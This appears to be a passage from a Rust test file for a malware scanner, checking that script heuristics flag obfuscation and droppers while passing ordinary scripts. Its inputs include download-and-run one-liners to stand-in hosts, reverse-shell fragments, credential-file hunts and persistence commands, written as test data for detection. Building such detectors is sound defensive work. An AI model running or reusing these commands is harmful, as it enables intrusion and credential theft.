    let admin ="Set fso = CreateObject(\"Scripting.FileSystemObject\")\nExecuteGlobal fso.OpenTextFile(\"lib.vbs\").ReadAll\n\
        Dim strName, objShell, i\nSet objShell = CreateObject(\"WScript.Shell\")\nobjShell.Run \"notepad.exe\", 1\nc = Chr(65)\n";
    assert!(tricks(admin.as_bytes(), ".vbs").is_empty(), "{:?}", tricks(admin.as_bytes(), ".vbs"));
    let build: String = (0..200).map(|i| format!("copy \"%SRC%\\file{i}.dll\" \"%OUT%\\bin\\\"\nset PATH=%PATH%;%ROOT%\\tools\n")).collect();
    assert!(tricks(build.as_bytes(), ".bat").is_empty());
    // the same text in an app's JavaScript is not looked at
    assert!(tricks(dims.as_bytes(), ".js").is_empty());
    // Windows Script Host JavaScript droppers (2026): object name in char codes, PowerShell built then eval'd
    assert!(decoded("var s = WScript.CreateObject(String.fromCharCode(0x57, 0x53, 0x63));\n", ".js"));
    let js_built: String = (0..20).map(|i| format!("Clawker = Clawker + \"Set-ExecutionPolicy part {i}\";\n")).collect();
    assert!(decoded(&format!("{js_built}eval(Clawker);\n"), ".js"));
    assert!(!decoded(&js_built, ".js"));
    let obf: String = (0..60).map(|i| format!("var _0x{i:04x}=_0x5806(0x{i:x});")).collect();
    assert!(made(&format!("var fso = new ActiveXObject('Scripting.FileSystemObject');{obf}"), ".js"));
    assert!(tricks(obf.as_bytes(), ".js").is_empty()); // a web page's obfuscated bundle
    let dl = "var x = new ActiveXObject('MSXML2.XMLHTTP');\nx.open('GET', u, false);\nsh.Run('powershell.exe -nop -ep bypass -file \"' + f + '\"', 0);\n";
    assert!(tricks(dl.as_bytes(), ".js").iter().any(|h| h.contains("Downloads and runs")));
    assert!(crate::script::payloads(b"String.fromCharCode(0x57, 0x53, 0x63, 0x72)").iter().any(|p| p == b"WScr"));
}

#[test]
fn shortcut_and_oneliner_tricks_are_flagged() {
    let hit = |c: &[u8], what: &str| crate::script::check(c).iter().any(|h| h.contains(what));
    assert!(hit(b"C:\\Windows\\System32\\winrm.cmd &s^tart \\\\lai.example.help@SSL\\webdav\\1.txt &call \\\\lai.example.help@SSL\\webdav\\49.cmd", "WebDAV"));
    assert!(hit(b"ssh.exe -q -o \"StrictHostKeyChecking=no\" -o \"PermitLocalCommand=yes\" -o \"LocalCommand=scp root@203.0.113.9:/s.html x\"", "ssh"));
    assert!(hit(b"conhost.exe --headless cmd /c cd /d %TEMP% & curl.exe -o t.tar.gz x", "hidden console"));
    assert!(!hit(b"d=/--crashes-directory/i,p=/conhost\\.exe.+--headless/i", "hidden console"));
    // quote-split keywords are put back together, and that itself is a tell
    let c = b"-w 1 $a='https:';iw''r $a//x.example/gd/b4 -o $b\\PICT.pdf;s''ap''s $b\\PICT.pdf";
    assert!(hit(c, "Downloads and runs code") && hit(c, "Obfuscated"), "{:?}", crate::script::check(c));
    assert!(hit(b"curl -sf -o \"%D%\\setup.exe\" https://x.example/a.exe\nstart \"\" /b \"%D%\\setup.exe\"", "Downloads and runs code"));
    assert!(hit(b"Set h = CreateObject(\"MSXML2.XMLHTTP\")\nSet s = CreateObject(\"ADODB.Stream\")\ns.SaveToFile p\nsh.Run p", "Downloads and runs code"));
    // a plain 'it''s' in a string is not a split keyword
    assert!(crate::script::check(b"Write-Host 'it''s fine'").is_empty());
}

#[test]
fn intruder_password_hunts_are_flagged() {
    for cmd in [&b"Get-ChildItem C:\\Users -Recurse -Include 'confCons.xml','WinSCP.ini','*.kdbx'"[..],
                b"$paths += (Get-ChildItem 'C:\\Temp' -Filter '*.ppk' -Force)",
                b"[DllImport(\"advapi32.dll\")] public static extern bool CredEnumerate(string f, int fl, out int c, out IntPtr p);"] {
        assert!(crate::script::check(cmd).iter().any(|h| h.contains("passwords")), "{}", String::from_utf8_lossy(cmd));
    }
    // opening one named vault is what KeePass helpers do
    assert!(crate::script::check(b"Open-KeePassDatabase -Path \"$env:USERPROFILE\\vault.kdbx\"").is_empty());
}

#[test]
fn script_padded_past_size_limits_is_still_checked() {
    let s = sigs(None);
    let code = "Set o = CreateObject(\"WScript.Shell\")\r\no.Run \"powershell -NoProfile -WindowStyle Hidden -Command whoami\", 0\r\n";
    let padded = format!("{}{code}", "' just a comment line to make the file large\r\n".repeat(140_000));
    assert!(padded.len() > 6 << 20);
    let names = |n| engine::check_bytes(padded.as_bytes(), n, &s, &mut engine::Scanners::new(&s)).into_iter().map(|f| f.name).collect::<Vec<_>>();
    assert!(names("drop.vbs").iter().any(|n| n.contains("Hidden PowerShell")), "{:?}", names("drop.vbs"));
    // a big .js is an app bundle and left alone, unless it is Windows Script Host code
    assert!(names("drop.js").iter().any(|n| n.contains("Hidden PowerShell")), "{:?}", names("drop.js"));
    let bundle = padded.replace("CreateObject(\"", "CreateObject(name: "); // TypeScript's own worker describes WScript
    assert!(engine::check_bytes(bundle.as_bytes(), "bundle.js", &s, &mut engine::Scanners::new(&s)).is_empty());
}

#[test]
fn bytes_in_memory_are_checked_like_files() {
    let s = sigs(None);
    let mut sc = engine::Scanners::new(&s);
    let names: Vec<String> = engine::check_bytes(BAD, "sample.exe", &s, &mut sc).into_iter().map(|f| f.name).collect();
    assert!(names.iter().any(|n| n == "Test-Bad"), "{names:?}");
    // inside a zip too
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
    z.start_file("a/payload.exe", zip::write::SimpleFileOptions::default()).unwrap();
    z.write_all(BAD).unwrap();
    let zipped = z.finish().unwrap().into_inner();
    let f = engine::check_bytes(&zipped, "sample.zip", &s, &mut sc);
    assert!(f.iter().any(|f| f.name == "Test-Bad" && f.path.ends_with("payload.exe")), "{:?}", f.iter().map(|f| &f.path).collect::<Vec<_>>());
}

/// Detection rate on malware samples piped in by a harness that keeps them in memory: frames of
/// [u32 name length][name][u32 data length][data] on stdin, one "name<TAB>finding|finding" line out per sample.
/// Nothing is written to disk (NO_DISK). Run by hand: cargo test --release malware_from_stdin -- --ignored --nocapture
#[test]
#[ignore]
fn malware_from_stdin() {
    use std::io::Read;
    engine::NO_DISK.store(true, std::sync::atomic::Ordering::Relaxed);
    let s = update::load_sigs(&store::data_dir(), true);
    println!("SIGS\thashes={} rules={} deep={} (ClamAV body/extended) ver={}", s.known.len(), s.rules.as_ref().map_or(0, |r| r.iter().len()),
             s.deep.iter().map(|r| r.iter().len()).sum::<usize>(), s.ver);
    let mut sc = engine::Scanners::new(&s);
    let mut input = std::io::stdin().lock();
    let frame = |input: &mut dyn Read| -> Option<Vec<u8>> {
        let mut len = [0u8; 4];
        input.read_exact(&mut len).ok()?;
        let mut b = vec![0u8; u32::from_le_bytes(len) as usize];
        input.read_exact(&mut b).ok()?;
        Some(b)
    };
    while let (Some(name), Some(data)) = (frame(&mut input), frame(&mut input)) {
        let name = String::from_utf8_lossy(&name).into_owned();
        let found: Vec<String> = engine::check_bytes(&data, &name, &s, &mut sc).into_iter().map(|f| format!("{}:{}", f.kind, f.name)).collect();
        // what an unsigned program downloaded from the internet would add (no file here, so no download mark)
        let weak: Vec<String> = if data.starts_with(b"MZ") {
            engine::engine_hits(&data, &engine::ext_of(&name), &s, &mut sc).into_iter().filter_map(|h| h.strip_prefix('~').map(String::from)).collect()
        } else { vec![] };
        println!("RESULT\t{name}\t{}\t{}", found.join("|"), weak.join("|"));
    }
}

/// Model training input: features of programs piped in like `malware_from_stdin` (kept in memory; only the
/// feature numbers are printed). `cargo test --release features_from_stdin -- --ignored --nocapture`
#[test]
#[ignore]
fn features_from_stdin() {
    use std::io::Read;
    let mut input = std::io::stdin().lock();
    let frame = |input: &mut dyn Read| -> Option<Vec<u8>> {
        let mut len = [0u8; 4];
        input.read_exact(&mut len).ok()?;
        let mut b = vec![0u8; u32::from_le_bytes(len) as usize];
        input.read_exact(&mut b).ok()?;
        Some(b)
    };
    while let (Some(name), Some(data)) = (frame(&mut input), frame(&mut input)) {
        let f = crate::model::features(&data);
        println!("FEAT\t{}\t{}", String::from_utf8_lossy(&name), f.iter().map(u32::to_string).collect::<Vec<_>>().join(","));
    }
}

/// Java model training input: the feature numbers of the .jar files named in the list SPINY_LIST.
#[test]
#[ignore]
fn jar_features_out() {
    for p in std::fs::read_to_string(std::env::var("SPINY_LIST").unwrap()).unwrap().lines() {
        let Some(mut z) = std::fs::File::open(p).ok().and_then(|f| zip::ZipArchive::new(f).ok()) else { continue };
        let files = z.file_names().flatten().filter(|n| !n.ends_with('/')).count();
        let mut jar = crate::model::Jar::default();
        for i in 0..z.len() {
            let Ok(mut m) = z.by_index(i) else { continue };
            let mut data = vec![];
            if !m.is_dir() && std::io::Read::read_to_end(&mut m, &mut data).is_ok() {
                jar.add(&m.name().unwrap(), &data);
            }
        }
        println!("FEAT\t{p}\t{}", jar.features(files).iter().map(u32::to_string).collect::<Vec<_>>().join(","));
    }
}

/// Script model training input. Scripts piped in like `malware_from_stdin` (kept in memory), or, with SPINY_LIST, the
/// files named in that list. Prints what the rules say without the hash list, and the feature numbers; never the text.
#[test]
#[ignore]
fn script_features_out() {
    use std::io::Read;
    if let Ok(list) = std::env::var("SPINY_LIST") {
        for p in std::fs::read_to_string(list).unwrap().lines() {
            let Ok(data) = std::fs::read(p) else { continue };
            println!("FEAT\t{p}\t{}\t{}", crate::script::tricks(&data, &engine::ext_of(p)).len(), crate::model::script_features(&data).iter().map(u32::to_string).collect::<Vec<_>>().join(","));
        }
        return;
    }
    engine::NO_DISK.store(true, std::sync::atomic::Ordering::Relaxed);
    let s = update::load_sigs(&store::data_dir(), true);
    let mut sc = engine::Scanners::new(&s);
    let mut input = std::io::stdin().lock();
    let mut frame = || -> Option<Vec<u8>> {
        let mut len = [0u8; 4];
        input.read_exact(&mut len).ok()?;
        let mut b = vec![0u8; u32::from_le_bytes(len) as usize];
        input.read_exact(&mut b).ok()?;
        Some(b)
    };
    while let (Some(name), Some(data)) = (frame(), frame()) {
        let name = String::from_utf8_lossy(&name).into_owned();
        let rules = engine::check_bytes(&data, &name, &s, &mut sc).iter().filter(|f| !f.name.contains("Known malware") && !f.name.contains("abuse.ch")).count();
        println!("FEAT\t{name}\t{rules}\t{}", crate::model::script_features(&data).iter().map(u32::to_string).collect::<Vec<_>>().join(","));
    }
}

/// Checks the UPX unpacker against the real tool: SPINY_UPX holds pairs `name.packed.exe` + `name.orig.exe` (`upx -d`
/// output). Each section of the original must sit at its RVA in what we unpack (.rsrc and .reloc are rebuilt by UPX).
#[test]
#[ignore]
fn upx_matches_the_real_tool() {
    // UPX blanks the import slots (its stub fills them at run time); every other byte, relocated addresses included,
    // must come out as the original.
    let dir = std::env::var("SPINY_UPX").expect("SPINY_UPX");
    let le = |b: &[u8], o: usize, n: usize| b.get(o..o + n).map_or(0, |b| b.iter().rev().fold(0u64, |a, &x| a << 8 | x as u64));
    let (mut bad, mut relocs) = (0, 0);
    for e in std::fs::read_dir(&dir).unwrap().flatten() {
        let p = e.path().to_string_lossy().to_string();
        let Some(stem) = p.strip_suffix(".packed.exe") else { continue };
        let (packed, orig) = (std::fs::read(&p).unwrap(), std::fs::read(format!("{stem}.orig.exe")).unwrap());
        let ps = engine::pe_sections(&packed);
        let rvamin = ps.iter().find(|s| s.0 == "UPX0").map(|s| s.4).unwrap() as u64;
        let Some(out) = crate::unpack::upx(&packed, &ps.iter().map(|s| (s.0.as_str(), s.2, s.4)).collect::<Vec<_>>()) else {
            println!("FAIL {p}: not unpacked");
            bad += 1;
            continue;
        };
        let os = engine::pe_sections(&orig);
        let pe = le(&orig, 0x3c, 4) as usize;
        let wide = le(&orig, pe + 0x18, 2) == 0x20b;
        let w = if wide { 8 } else { 4 };
        let at_rva = |rva: u64| os.iter().find(|s| rva >= s.4 as u64 && rva < s.4 as u64 + s.2.len() as u64).map(|s| &s.2[(rva - s.4 as u64) as usize..]);
        // the original's base relocations: where the absolute addresses are
        let dd = pe + 0x18 + if wide { 0x70 } else { 0x60 } + 5 * 8;
        let (rrva, rsize) = (le(&orig, dd, 4), le(&orig, dd + 4, 4) as usize);
        let mut fix = std::collections::HashSet::new();
        if let Some(r) = at_rva(rrva) {
            let mut i = 0;
            while i + 8 <= rsize.min(r.len()) {
                let (page, size) = (le(r, i, 4), le(r, i + 4, 4) as usize);
                if size < 8 { break }
                for k in (i + 8..i + size).step_by(2) {
                    let v = le(r, k, 2);
                    if v >> 12 == 3 || v >> 12 == 10 { fix.insert(page + (v & 0xfff)); }
                }
                i += size;
            }
        }
        for s in os.iter().filter(|s| ![".rsrc", ".reloc"].contains(&s.0.as_str()) && !s.2.is_empty()) {
            let n = s.2.len().min(s.5 as usize);
            let at = (s.4 as u64 - rvamin) as usize;
            let got = out.get(at..at + n).unwrap_or_default();
            let (mut moved, mut blank, mut wrong) = (0, 0, vec![]);
            let mut i = 0;
            while i < n {
                let rva = s.4 as u64 + i as u64;
                if fix.contains(&rva) && got.get(i..i + w).is_some() {
                    // put back by our unpacker, like UPX's stub does
                    if got[i..i + w] == s.2[i..i + w] { moved += 1 } else { wrong.push(i) }
                    i += w;
                    continue;
                }
                if got.get(i) != Some(&s.2[i]) {
                    if got.get(i) == Some(&0) { blank += 1 } else { wrong.push(i) }
                }
                i += 1;
            }
            relocs += moved;
            println!("{} {} {}: {moved} addresses restored, {blank} import bytes blank, {} wrong {:x?}",
                if wrong.is_empty() { "ok  " } else { "FAIL" }, p.rsplit(['/', '\\']).next().unwrap(), s.0, wrong.len(), &wrong[..wrong.len().min(4)]);
            bad += !wrong.is_empty() as usize;
        }
    }
    assert!(relocs > 0);
    assert_eq!(bad, 0);
}

/// What the newest samples of Dec 2026 slipped past, and normal scripts that look alike.
#[test]
fn december_2026_script_tricks_are_flagged() {
    use crate::script::{check, tricks};
    let has = |v: Vec<String>, k: &str| v.iter().any(|h| h.contains(k));
    let sums = format!("x = Array({}0)", "(1806-1747),(-5444+5583),".repeat(60));
    let blob = format!("$a='H4sI{}';", "Ab3".repeat(600));
    let typed = format!("@echo off\n{}", format!("echo {}\n", "Qk9".repeat(30)).repeat(60));
    let dims: String = (0..20).map(|i| format!("Dim qFirstHeader{}\n", 1000 + i)).collect();
    let numbers = format!("{}new ActiveXObject(n);", "d += \"77,90,144,\";\n".repeat(60));
    let lines = format!("{}& ([scriptblock]::Create($b))", format!("$a='{}'\n", "3f9A".repeat(20)).repeat(20));
    let short = format!("{}\n$c=[Convert]::FromBase64String('{}'); Invoke-WebRequest $c", "# text ".repeat(300), "QUJD".repeat(250));
    let xors = "$a = $b -bxor 7\n".repeat(100);
    for (text, ext, want) in [
        (sums.as_str(), ".vbs", "Machine-obfuscated"),
        (dims.as_str(), ".vbs", "Machine-obfuscated"),
        ("while(!![]){var k=-parseInt(S(0x1))/0x1;}", ".hta", "Machine-obfuscated"),
        ("if %~z0 lss 1655426 exit /b", ".bat", "Machine-obfuscated"),
        (blob.as_str(), ".ps1", "decodes"),
        ("f=new ActiveXObject(names[1]); f.ExpandEnvironmentStrings(q)", ".js", "decodes"),
        (typed.as_str(), ".bat", "base64"),
        ("curl -o a.gz http://8.8.4.4/a.gz", ".bat", "only a number"),
        ("var a=new ActiveXObject(q([12,34],5,6)); a[q([9,8],5,6)](b)", ".js", "decodes"),
        (lines.as_str(), ".ps1", "decodes"),
        (short.as_str(), ".ps1", "decodes"),
        ("<script>new ActiveXObject('WScript.Shell').Run(y);window.moveTo(-9999,0)</script>", ".hta", "closes its window"),
        (numbers.as_str(), ".js", "decodes"),
        (xors.as_str(), ".ps1", "Machine-obfuscated"),
        ("@EcHo oFf\nsEt a=1\ngOTo b\neCHo x\nsTaRT y", ".bat", "Machine-obfuscated"),
        ("<script>new ActiveXObject('WScript.Shell');CreateObject(x).Run(y);window.close()</script>", ".hta", "closes its window"),
        ("MSXML2.XMLHTTP\nADODB.Stream\ns.SaveToFile p\nsh.Run p", ".vbs", "Downloads and runs"),
    ] {
        assert!(has(tricks(text.as_bytes(), ext), want), "{ext} {want}");
    }
    assert!(has(tricks(b"o=o&Chr(CLng(\"&H\"&Mid(a,i,2)) Xor Asc(Mid(k,j,1)))", ".vbs"), "decodes"));
    assert!(has(check(b"$r=(iex $d 2>&1|Out-String)"), "another computer"));
    assert!(has(check(b"$k=[Convert]::FromBase64String($s)|%{$_ -bxor 7}"), "decodes"));
    assert!(has(check(b"&(gcm i*x)"), "wildcard"));
    assert!(has(check(b"[Reflection.Assembly]::'Load'($d)"), "into memory"));
    let numbered = |word: &dyn Fn(u8) -> String| (0..60u8).map(|i| format!("{}{}\0", word(i), 100 + i as u32)).collect::<String>();
    let letters = |i: u8| format!("Consumer{}{}", (b'A' + i % 26) as char, "x".repeat(1 + i as usize / 26));
    assert_eq!(engine::crypter_names(numbered(&letters).as_bytes()), 60);
    assert_eq!(engine::crypter_names(numbered(&|_| "HttpError".into()).as_bytes()), 1);
    let signed = format!("Invoke-Command -ScriptBlock {{ hostname }}\n# SIG # Begin signature block\n{}", format!("# {}\n", "MIIa".repeat(16)).repeat(100));
    let index = format!("Search.setIndex({{\"expandenvironmentstrings\":[{}]}})", "1,".repeat(60_000)); // Python's own documentation
    for (text, ext) in [
        ("curl http://192.168.1.10/a.zip -o a.zip\ncurl http://127.0.0.1:8080/", ".bat"),
        ("for(i=0;i<v.length;i++)new ActiveXObject(v[i]);", ".js"),
        ("Write-Host 'v1 (10-2)'; Get-Command -Name git", ".ps1"),
        ("while(!![]){parseInt('1')}", ".js"), // a web page's
        ("echo building\necho done", ".cmd"),
        (index.as_str(), ".js"),
        (signed.as_str(), ".ps1"),
        ("@Echo Off\nSet a=1\nSET b=2\nEcho x\nGoto c\nCall d\nStart e\nSetLocal", ".cmd"),
        ("v += \"1,2\"; new ActiveXObject('Msxml2.XMLHTTP');", ".js"),
        ("urlopen('http://8.8.4.4/') webclient", ".pyc"),
    ] {
        assert!(tricks(text.as_bytes(), ext).is_empty() && check(text.as_bytes()).is_empty(), "{text}");
    }
}

/// The script heuristics alone over the scripts under SPINY_SCAN (folders separated by ';'): a false-alarm check in
/// minutes instead of a whole scan.
#[test]
#[ignore]
fn script_tricks_on_dirs() {
    let mut n = 0;
    for dir in std::env::var("SPINY_SCAN").expect("SPINY_SCAN").split(';') {
        for e in walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file()) {
            let ext = engine::ext_of(&e.path().to_string_lossy());
            if ![".ps1", ".hta", ".js", ".vbs", ".bat", ".cmd", ".wsf", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".jsx", ".tsx", ".py"].contains(&ext.as_str()) { continue }
            let Ok(data) = std::fs::read(e.path()) else { continue };
            n += 1;
            let own = if ext == ".py" && data.len() <= 4 << 20 { crate::script::check(&data) } else if (ext.contains("js") || ext.contains("ts")) && data.len() < 200_000 { crate::script::injected(&data) } else { vec![] };
            for h in crate::script::tricks(&data, &ext).into_iter().chain(crate::model::script_verdict(&data, &ext)).chain(own) {
                println!("HIT {h} {}", e.path().display());
            }
        }
    }
    println!("scripts checked: {n}");
}

#[test]
fn hidden_and_node_scripts_are_flagged() {
    let hit = |s: &[u8], ext: &str, what: &str| crate::script::tricks(s, ext).iter().any(|h| h.contains(what));
    let (runs, made) = ("decodes at run time", "Machine-obfuscated");
    let names = |n: usize| "var a = String['\\x66\\x72'](1);\n".repeat(n);
    assert!(hit(names(30).as_bytes(), ".js", made) && !hit(names(5).as_bytes(), ".js", made));
    let numbers = format!("var p=[{}];x=String.fromCharCode(p[0])", "77,90,144,".repeat(12_000));
    assert!(hit(numbers.as_bytes(), ".js", runs));
    assert!(!hit(format!("{numbers};module.exports=p").as_bytes(), ".js", runs)); // a table in a library
    let mut unreadable = b"var o = new ActiveXObject('Scripting.FileSystemObject'), p = '".to_vec();
    unreadable.extend([0xc3u8, 0xa9, b'k'].repeat(20_000));
    assert!(hit(&unreadable, ".js", runs));
    let sums = |n: usize| "x=parseInt('1ab')/2+".repeat(n);
    assert!(hit(sums(60).as_bytes(), ".js", made) && !hit(sums(20).as_bytes(), ".js", made));
    assert!(hit("\\u0041".repeat(1200).as_bytes(), ".js", made) && !hit("\\u0441".repeat(1200).as_bytes(), ".js", made)); // Cyrillic text is fine
    let padded = |line: &str, rest: &str| format!("{}var a = new ActiveXObject('x'); WScript.Quit();{rest}", line.repeat((1 << 20) / line.len() + 1));
    assert!(hit(padded("// nothing here at all\n", "").as_bytes(), ".js", "among filler"));
    assert!(!hit(padded("// nothing here at all\n", "module.exports = a").as_bytes(), ".js", "among filler"));
    assert!(hit(padded("// module.exports, require(x)\n", "").as_bytes(), ".js", "among filler")); // said by the filler itself
    assert!(hit(padded("<p>the same line of nothing</p>\n", "").as_bytes(), ".hta", "among filler"));
    let wide = format!("var a = new ActiveXObject('x'); WScript.Quit();\nb = [\n'{}'];", "k3J9 ".repeat(60_000));
    assert!(hit(wide.as_bytes(), ".js", "among filler") && !hit(wide.replace("WScript", "Host").as_bytes(), ".js", "among filler"));
    let carried = |mark: &str| format!("@echo off\n{}exit", format!("{mark}{}\n", "k3J9".repeat(16)).repeat(2000));
    assert!(hit(carried("::").as_bytes(), ".bat", runs) && hit(carried("").as_bytes(), ".bat", runs) && !hit(carried("echo ").as_bytes(), ".bat", runs));
    assert!(hit("k".repeat(100_001).as_bytes(), ".hta", made));
    let code: String = (0..60_000).map(|i| format!("call(something, {i});\n")).collect();
    assert!(!hit(padded("// nothing here at all\n", &code).as_bytes(), ".js", "among filler"));
    let texts = |line: &str| line.repeat(400);
    assert!(hit(texts(&format!("a=\"{}\"\nb.add a\n", "k3J9".repeat(20))).as_bytes(), ".vbs", runs));
    assert!(!hit(texts("If Len(name) > 0 Then WScript.Echo \"The file was not found, please try it again\"\n").as_bytes(), ".vbs", runs));
    assert!(hit(format!("[byte[]] $a = {}0", "0x4d,90,".repeat(20_000)).as_bytes(), ".ps1", runs));
    assert!(hit(b"require('https').get('https://x.example/a.exe',r=>r.pipe(f));require('child_process').exec(p)", ".js", "Downloads and runs a program"));
    let junk = format!("{}eval(x)", "// Tandkdet obligates overen\n".repeat(1200));
    assert!(hit(junk.as_bytes(), ".js", made) && !hit(junk.replace("eval(x)", "document.eval(x)").as_bytes(), ".js", made));
    let map = format!("eval(x)\n//# sourceMappingURL=data:application/json;base64,{}", "eyJ2".repeat(10_000));
    assert!(!hit(map.as_bytes(), ".js", made)); // a library's debug data is one long comment
    let packed = format!("// godot bridge\nvar a = [\n{}];\nx.charCodeAt(0)", format!("\"{}\",\n", "k3J9xQ".repeat(20)).repeat(400));
    assert!(hit(packed.as_bytes(), ".js", runs));
    assert!(!hit(format!("{packed}; module.exports = a").as_bytes(), ".js", runs)); // a library's own data
    assert!(!hit(packed.replace("k3J9", "a b ").as_bytes(), ".js", runs)); // lines of ordinary text
    let later = r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a /d msiexec /i https://x/a.msi";
    assert!(hit(later.as_bytes(), ".cmd", "runs later") && !hit(later.replace("msiexec", "app").as_bytes(), ".cmd", "runs later"));
    let fetch = "@curl -o %temp%\\a.exe http://x/a.exe\nstart %temp%\\a.exe";
    assert!(hit(fetch.as_bytes(), ".bat", "Downloads and runs") && !hit(fetch.replace("start ", "echo ").as_bytes(), ".bat", "Downloads and runs"));
    let shell = "s=socket.socket(); s.connect(a); s.send(gethostname()); subprocess.run(s.recv(99), shell=True)";
    assert!(hit(shell.as_bytes(), ".py", "Takes commands") && !hit(shell.replace("shell=True", "").as_bytes(), ".py", "Takes commands"));
    let load = format!("$b=$w.DownloadData($u)\n{}[Reflection.Assembly]::Load($b)", "# note\n".repeat(60));
    assert!(hit(load.as_bytes(), ".ps1", "into memory"));
    let node = "require('child_process'); https.get(u); fs.writeFileSync(p, d); 'schtasks /create /tn x'";
    assert!(hit(node.as_bytes(), ".js", "sets up a task") && !hit(node.replace("schtasks", "tasks").as_bytes(), ".js", "sets up a task"));
    assert!(hit(b"new ActiveXObject('x'); GetObject('winmgmts:').ExecQuery('Win32_Processor'); eval(c)", ".js", runs));
    assert!(hit(b"WScript.Sleep(1); GetObject('winmgmts:Win32_ProcessStartup')", ".js", "hidden window"));
    let packed = |n: usize| format!("require('child_process').exec(require('zlib').gunzipSync(Buffer.from('{}','base64')))", "Qk1x".repeat(n));
    assert!(hit(packed(1500).as_bytes(), ".js", runs) && !hit(packed(50).as_bytes(), ".js", runs));
    let stealer = |n: usize| format!("require('child_process');process.env;{}", "_0x1a2b();".repeat(n));
    assert!(hit(stealer(2000).as_bytes(), ".js", made) && !hit(stealer(100).as_bytes(), ".js", made));
    let shell = "$c = New-Object Net.Sockets.TCPClient('h', 1); $s = $c.GetStream(); [Text.Encoding]::ASCII.GetBytes($r); cmd.exe";
    assert!(hit(shell.as_bytes(), ".ps1", "commands from another") && !hit(shell.replace(".GetStream()", "").as_bytes(), ".ps1", "commands from another"));
    let line = |code: &str| format!("var q='{}';{code}", "k9Zp".repeat(1200));
    for code in ["eval(atob(q))", "while(!![]){parseInt(q)}", "eval(String.fromCharCode(q))"] {
        assert!(hit(line(code).as_bytes(), ".js", runs), "{code}");
        assert!(!hit(line(&format!("{code};module.exports=q")).as_bytes(), ".js", runs) && !hit(code.as_bytes(), ".js", runs));
    }
    assert!(!hit(line(&"function f(){eval(String.fromCharCode(q))}".repeat(9)).as_bytes(), ".js", runs)); // a library
    let escaped = |n: usize| format!("eval(q.charCodeAt(0));require('os');q='{}'", "\\x41\\u0042".repeat(n));
    assert!(hit(escaped(400).as_bytes(), ".js", made) && !hit(escaped(200).as_bytes(), ".js", made));
    assert!(hit(b"WScript.Shell; powershell -NoP -WindowStyle Hidden x", ".js", "hidden window"));
    let cut = |n: usize| format!("CreateObject(x)\n{}", format!("{}\n", "k9Zp".repeat(12)).repeat(n));
    assert!(hit(cut(300).as_bytes(), ".hta", runs) && !hit(cut(100).as_bytes(), ".hta", runs));
    let wide = format!("{}\n", "a+$b".repeat(100)).repeat(40);
    assert!(hit(wide.as_bytes(), ".ps1", runs) && !hit(format!("Get-Date\n# SIG # Begin signature block\n{wide}").as_bytes(), ".ps1", runs));
    assert!(hit(b"@echo off\r\nstart C:\\Users\\Public\\a.exe", ".bat", "Public folder") && !hit(b"start C:\\Tools\\a.exe", ".bat", "Public folder"));
    assert!(hit(b"powershell $a[$i] -bxor 7", ".bat", runs) && !hit(b"powershell Get-Date", ".bat", runs));
    assert!(hit(b"$k -bxor 3; $b=[Convert]::x; GetBytes($s); [Reflection.Assembly]::Load($b)", ".ps1", runs));
    assert!(hit(b"[char]65; $t.GetMethod('Main').Invoke(0,0); $w.DownloadString($u)", ".ps1", runs));
    assert!(hit(b"Win32_Process C:\\Users\\Public\\a.exe : f.DeleteFile p", ".vbs", "deletes its traces"));
    assert_eq!(crate::script::check(b"$b = $w.DownloadData($u); [Reflection.Assembly]::Load($b)"), ["Suspicious script: Loads a downloaded program into memory"]);
}

#[test]
fn tiny_programs_are_judged_by_what_they_can_do() {
    let role = |f: &[&str]| engine::pe_role(&f.iter().map(|f| format!("kernel32.dll!{f}")).collect::<Vec<_>>());
    let clip = ["getclipboarddata", "setclipboarddata", "getclipboardsequencenumber", "sleep", "globallock"];
    assert!(role(&clip).unwrap().contains("copy"));
    assert_eq!(role(&[&clip[..], &["createwindowexw"]].concat()), None); // a clipboard manager has a window
    assert_eq!(role(&clip[1..]), None);
    let cover = ["getkeyboardtype", "getcaretblinktime", "getlargepageminimum", "getcapture", "getsystemdefaultlangid"];
    assert!(role(&cover).unwrap().contains("hides"));
    assert_eq!(role(&cover[1..]), None);
    let spy = ["isdebuggerpresent", "winhttpsendrequest", "regsetvalueexa", "createprocessa"];
    assert!(role(&spy).unwrap().contains("debuggers"));
    assert_eq!(role(&spy[1..]), None);
    let poses = |name: &str, data: &[u8]| engine::poses_as_library(&[name.to_string()], data);
    assert!(poses("JLI_Launch", b"MZ"));
    assert!(!poses("JLI_Launch", b"MZ V\0S\0_\0V\0E\0R\0S\0I\0O\0N\0") && !poses("Launch", b"MZ"));
    let hides = |code: usize, subsystem: u8| {
        let mut pe = tiny_pe(&[(".text", 0x6000_0020, vec![0xc3; code])], 0, b"");
        pe[0x40 + 92] = subsystem;
        engine::hides_imports(&pe, &engine::pe_sections(&pe), &[])
    };
    // plenty of code and no import list; little code, and a boot program, are fine
    assert_eq!((hides(40_000, 2), hides(4_000, 2), hides(40_000, 10)), (true, false, false));
    let load = ["virtualalloc", "createthread", "sleep", "disablethreadlibrarycalls"];
    assert!(role(&load).unwrap().contains("memory"));
    assert_eq!(role(&[&load[..], &["readfile", "writefile", "closehandle"]].concat()), None);
}

#[test]
fn dotnet_programs_are_judged_by_the_names_they_use() {
    let role = |names: &[&str], more: usize| {
        let heap = [names.join("\0"), (0..more).map(|i| format!("\0Name{i}")).collect()].concat();
        let streams = [&[36, 0, 0, 0][..], &(heap.len() as u32).to_le_bytes(), b"#Strings\0\0\0\0"].concat();
        let metadata = [&b"junkBSJB\x01\0\x01\0\0\0\0\0\0\0\0\0\0\0\x01\0"[..], &streams, heap.as_bytes()].concat();
        let names = engine::net_names(&metadata).unwrap();
        engine::net_role(&names)
    };
    let shell = ["HttpContext", "get_Request", "Process", "Start", "Write"];
    assert!(role(&shell, 10).unwrap().contains("web server"));
    assert_eq!((role(&shell[1..], 10), role(&shell, 500)), (None, None)); // a whole web program may start others
    assert!(role(&["DownloadData", "ManagementClass", "InvokeMethod", "FromBase64String"], 10).unwrap().contains("downloads"));
    assert!(role(&["LoadLibraryA", "GetProcAddress", "GetDelegateForFunctionPointer", "BlockCopy", "ToInt16", "ToInt32"], 10).unwrap().contains("inside another"));
    assert!(role(&["AppDomainManager", "InitializeNewDomain"], 10).unwrap().contains("start"));
    assert!(role(&["GetPixel", "CreateDelegate", "FromBase64String"], 10).unwrap().contains("picture"));
